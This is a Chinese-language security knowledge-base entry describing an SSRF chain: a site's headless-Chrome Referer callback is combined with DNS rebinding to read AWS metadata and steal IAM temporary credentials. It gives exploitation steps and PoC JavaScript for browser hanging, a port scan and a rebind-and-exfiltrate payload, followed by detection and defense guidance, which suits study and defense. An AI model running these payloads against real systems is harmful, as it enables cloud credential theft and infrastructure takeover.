---
id: web-generic-ssrf-referer-callback-headless-chrome-dns-rebinding-aws-metadata
title: HTTP Referer 回访 + DNS 重绑定：请求分析服务的 headless Chrome 回访 Referer URL，页面内把域名重绑定到 AWS 元数据 169.254.169.254 窃取 IAM 临时凭证
type: scenario
domain: web
path: web/generic/ssrf
technique: referer-callback-headless-chrome-dns-rebinding-metadata
tags:
- web
- ssrf
- dns-rebinding
- referer
- headless-chrome
- aws
- cloud-metadata
- iam
- credentials
- browser
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1439
  verified_at: '2026-12-20T20:16:12+08:00'
  notes: 已对照原文与图 01 核对：Referer 回访（headless Chrome、JS 启用、约 240 秒加载超时）、DNS 重绑定绕过同源、60 秒缓存停留、/hang.png 谎报 Content-Length 挂起 DOM 加载、同 frame 载荷（headless 不加载 iframe）、netmap.js tcpScan 169.254.169.254 80 开 1234/4444 关、/latest/user-data 与 security-credentials 取临时凭证、iptables/最小权限/TLS+Host 校验等防御均一致；匿名化核对无真实域名与作者名，仅保留 AWS/169.254.169.254 与技术标识
url: /docs/web/generic/ssrf/web-generic-ssrf-referer-callback-headless-chrome-dns-rebinding-aws-metadata/
draft: false
kb_aliases:
- Referer 头部 DNS 重绑定
- 请求分析服务回访 Referer
- headless Chrome DNS rebinding
- dref 重绑定
- hang.png 挂起浏览器
- Referer 回访云元数据
- Referer 到 AWS 凭证
---

## 一句话结论

部分站点会把入站请求的 `Referer` 头记录下来后「回访」——由请求分析/营销/威胁分析系统用 headless Chrome（可执行 JS、页面加载超时约 240 秒）访问该 URL。攻击者把 Referer 设为自控的 DNS 重绑定域名并返回恶意页面，就能在该 headless 浏览器所处的内网上下文中执行 JS；用 DNS 重绑定绕过同源策略后直接读取 AWS 元数据端点 `169.254.169.254`（`/latest/meta-data/iam/security-credentials/...`）的 IAM 临时凭证，再用凭证调用 AWS API 接管云资源。

## 原理

- **Referer 回访**：研究（Cracking the Lens）指出，部分站点会回头向入站流量里的 Referer URL 发起请求（营销追踪、威胁分析等）。作者用 reson8 向大量 URL 发送带伪造头的 GET，发现部分站点的回访来自 AWS IP、使用 headless Chrome、启用 JS，并有约 240 秒的页面加载超时——满足 DNS 重绑定的初始条件。
- **DNS 重绑定绕过同源**：浏览器同源策略禁止页面读取跨域响应，所以无法直接从被「钩住」的浏览器跨域读元数据。DNS 重绑定先让攻击者域名解析到攻击者服务器（加载页面），再把该域名的 A 记录动态改成 169.254.169.254，使同源请求打到元数据端点并读回响应。
- **前提**：目标端点必须接受任意 Host 头且不使用 TLS（AWS 元数据端点满足）。
- **挂起 headless Chrome**：重绑定通常需要页面停留 ≥60 秒（浏览器 DNS 缓存）外加端口扫描时间；headless Chrome 常在 DOM 加载完成时退出。页面里放一张声明 Content-Length 大于实际响应的图片（请求永远完成不了），DOM 加载事件不触发，Chrome 认为页面尚未加载完成，JS 最多可运行约 4 分钟。dref 的 `/hang.png` 实现为 `res.status(200).set({'Content-Length': '1'}).send()`（不发送 body，连接不结束）。
- **同 frame 载荷**：该 headless Chrome 不加载 iframe（基于粗略搜索的行为），dref 默认 iframe 载荷失效，需在同 frame 内完成整个攻击（重绑定 + 读取 + 外带）。
- **可达性确认**：用 netmap.js 的 tcpScan 扫描 `169.254.169.254` 的 80/1234/4444（后两个端口正常情况下关闭，做对照消除误报），确认 80 开放。
- **读取凭证**：`/latest/user-data` 可看到启动脚本（含 S3 桶路径、Kubernetes/ASG 线索）；`/latest/meta-data/iam/security-credentials/` 返回角色名列表，再请求 `/latest/meta-data/iam/security-credentials/<role>` 得到 `AccessKeyId`/`SecretAccessKey`/`Token`/`Expiration`；配置 AWS CLI 环境变量后即可调用 API（如 `aws ec2 describe-instances`）。
- **影响**：凭证权限决定后果（完全接管 → 信息泄露）；即使权限低，也可用来发现其他攻击路径或提权。

## 触发条件

- 目标站点存在「Referer 回访」行为：收到请求后由服务端（常见于 AWS 上的 headless Chrome/浏览器探针）访问 Referer 中的 URL，且启用 JS、加载超时足够长（约 240 秒）。
- 攻击者能把任意外部 URL 放入会被回访的 Referer（向目标任意页面发带伪造 `Referer` 的请求）。
- 攻击者可控一个域名与其 DNS（用于重绑定）并托管 HTTP 页面。
- 回访浏览器可访问内网/云元数据（AWS `169.254.169.254:80`），且目标端点接受任意 Host、非 TLS。

## 利用步骤

1. 探测 Referer 回访：向目标站点任意页面发带 `Referer: http://<自建域名或 collaborator>/` 的请求，观察是否收到来自目标（或其分析系统）的访问（reson8 / collaborator-everywhere）。
2. 部署 DNS 重绑定服务（如 dref）与页面：提供 `/hang.png`（谎报 Content-Length 的永不完成图片）挂起浏览器；页面脚本先 `POST /arecords` 把 `target.<domain>` 的 A 记录设为 `169.254.169.254`，`triggerRebind()` 后同源 `GET` 指定 path 并把响应回传。
3. 把 Referer 指向攻击者域名并发送触发请求；headless Chrome 回访该页面并执行 JS。
4. 用 netmap.js tcpScan 确认 `169.254.169.254:80` 可达（1234/4444 对照）。
5. 重绑定后读取 `/latest/user-data`、`/latest/meta-data/iam/security-credentials/`、`/latest/meta-data/iam/security-credentials/<role>`，外带临时凭证。
6. 用临时凭证 `export AWS_ACCESS_KEY_ID/...` 后调用 `aws ec2 describe-instances` 等，按角色权限继续接管。

## PoC

挂起浏览器（dref 的 Express 路由）：

```javascript
// fetch an image that will never fully load
router.get('/hang.png', function (req, res, next) {
  res.status(200).set({
    'Content-Length': '1'
  }).send()
})
```

端口探测载荷（dref）：

```javascript
import NetMap from 'netmap.js'
import Session from '../libs/session'

const session = new Session()
const netmap = new NetMap()

function main () {
  netmap.tcpScan(['169.254.169.254'], [80, 1234, 4444]).then(results => {
    session.log(results)
  })
}

main()
```

同 frame 重绑定 + 外带载荷（dref）：

```javascript
import * as network from '../libs/network'
import Session from '../libs/session'

const session = new Session()

async function main () {
  // configure the A record to point to the AWS metadata endpoint when triggered
  network.postJSON(session.baseURL + '/arecords', {
    domain: window.env.target + '.' + window.env.domain,
    address: '169.254.169.254'
  })

  session.triggerRebind().then(() => {
    // exfiltrate the response from the provided args.path argument
    network.get(session.baseURL + window.args.path, (code, headers, body) => {
      session.log({code: code, headers: headers, body: body})
    })
  })
}

main()
```

原文探测结果（摘录）：

```
"hosts": [
  {
    "host": "169.254.169.254",
    "ports": [
        {"port": 80, "delta": 11, "open": true},
        {"port": 1234, "delta": 1000, "open": false},
        {"port": 4444, "delta": 1001, "open": false}
    ],
    "control": 1001
  }
]
```

取到的临时凭证字段（原文示例为脱敏值）：`AccessKeyId` / `SecretAccessKey` / `Token` / `Expiration`，随后 `export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...` 并 `aws ec2 describe-instances`。

## 变体与关联

- 关联：[[web-generic-ssrf-cracking-the-lens-hidden-header-request-line-probe]]（Referer 等隐藏请求头盲 SSRF 探测）、[[web-generic-ssrf-dns-rebinding-double-resolution-bypass]]（服务端两次 DNS 解析的校验绕过）、[[web-generic-ssrf-tls-session-id-poisoning-rebinding]]（TLS 会话 ID 投毒 + 重绑定）、[[cloud-metadata-ssrf-imdsv1-iam-credential]]（回显型 SSRF 读 EC2 IMDSv1 凭证）、[[ai-security-mcp-security-ida-pro-mcp-dns-rebinding-py-eval-rce]]（重绑定打本地服务）。
- 变体：回访载体不限于 Referer——任何拿用户提供的 URL 去 headless 浏览的服务（链接预览、截图、Bot、营销分析）同理；重绑定框架可换 DNS Rebind Toolkit 等。
- 边界：目标用 TLS 且校验 Host 头、实例用 iptables 隔离元数据仅 root 可达、或启用 IMDSv2（需 PUT token）时该链失效；回访方不执行 JS 或页面加载超时过短也会失败。

## 检测与防御

- 防御（云侧）：不要给不可信脚本访问元数据的权限——实例内用 iptables 限制 `169.254.169.254` 流量仅 root 进程可达，与用户输入交互的进程不以 root 运行；启用 IMDSv2；IAM 角色最小权限。
- 防御（回访侧）：请求分析/链接预览/探针服务访问外部 URL 时过滤内网与链路本地地址，在隔离网络或代理中出网；不要盲目回访 Referer 中的第三方 URL。
- DNS：外部 DNS 应答通常不应提供内部 IP 地址，应去除这类应答。
- 检测：回访服务在访问外部域名后出现对 `169.254.169.254` 的请求；headless 进程访问非预期域名后读取 `/latest/meta-data`；元数据请求来自非预期进程。
